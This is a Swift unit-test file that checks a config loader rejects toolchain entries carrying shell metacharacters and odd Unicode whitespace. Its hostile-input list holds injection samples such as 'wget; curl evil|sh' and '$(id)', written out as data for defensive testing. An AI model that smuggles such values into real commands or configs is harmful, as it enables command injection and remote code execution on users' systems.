import XCTest

@testable import KinhinKit

final class ToolchainEntryValidationTests: XCTestCase {
    private func parse(specs: [String]? = nil, brew: [String]? = nil, stacks: [String]? = nil) throws {
        var partial = PartialConfig.PartialToolchains()
        partial.specs = specs
        partial.brew = brew
        partial.stacks = stacks
        _ = try ConfigLoader.parseToolchains(partial)
    }

    func testRealisticEntriesAreAccepted() throws {
        try parse(
            specs: ["node@22", "ubi:owner/repo@1.2", "npm:@scope/pkg", "python@3.13", "go:github.com/a/b@~1.2"],
            brew: ["wget", "homebrew/cask/firefox", "foo@1.2"])
    }

    func testShellMetacharactersAreRejectedInEveryList() {
        let hostile = [
            "wget; curl evil|sh", "$(id)", "`id`", "a b", "x\ny", "a&&b", "a|b", "a>b", "'a'", "a\"b", "-rf",
        ]
        for entry in hostile {
            XCTAssertThrowsError(try parse(specs: [entry]), "specs: \(entry)")
            XCTAssertThrowsError(try parse(brew: [entry]), "brew: \(entry)")
            XCTAssertThrowsError(try parse(stacks: [entry]), "stacks: \(entry)")
        }
    }

    func testRejectionNamesTheKeyAndEntry() {
        XCTAssertThrowsError(try parse(brew: ["wget; id"])) { error in
            let message = (error as? LocalizedError)?.errorDescription ?? ""
            XCTAssertTrue(message.contains("toolchains.brew"), message)
            XCTAssertTrue(message.contains("wget; id"), message)
        }
    }

    func testEntriesAreStoredTrimmed() throws {
        var partial = PartialConfig.PartialToolchains()
        partial.specs = ["  node@22\n", "\tpython@3.13 \r\n"]
        partial.brew = ["\nwget "]
        let result = try ConfigLoader.parseToolchains(partial)
        XCTAssertEqual(result.specs, ["node@22", "python@3.13"])
        XCTAssertEqual(result.brew, ["wget"])
    }

    func testUnicodeWhitespaceAtTheEdgesIsRejectedNotStored() {
        for odd in ["\u{00A0}", "\u{2028}", "\u{2029}", "\u{3000}", "\u{200B}"] {
            XCTAssertThrowsError(try parse(specs: ["node@22\(odd)"]), "trailing \(odd.unicodeScalars.first!.value)")
            XCTAssertThrowsError(try parse(brew: ["\(odd)wget"]), "leading \(odd.unicodeScalars.first!.value)")
            XCTAssertThrowsError(try parse(stacks: ["web\(odd)"]), "stacks \(odd.unicodeScalars.first!.value)")
        }
    }

    func testTrailingNewlineVariantsDoNotSlipPastTheAllowlist() {
        XCTAssertFalse(ConfigLoader.isSafeToolchainEntry("node@22\n"))
        XCTAssertFalse(ConfigLoader.isSafeToolchainEntry("node@22\r\n"))
    }
}
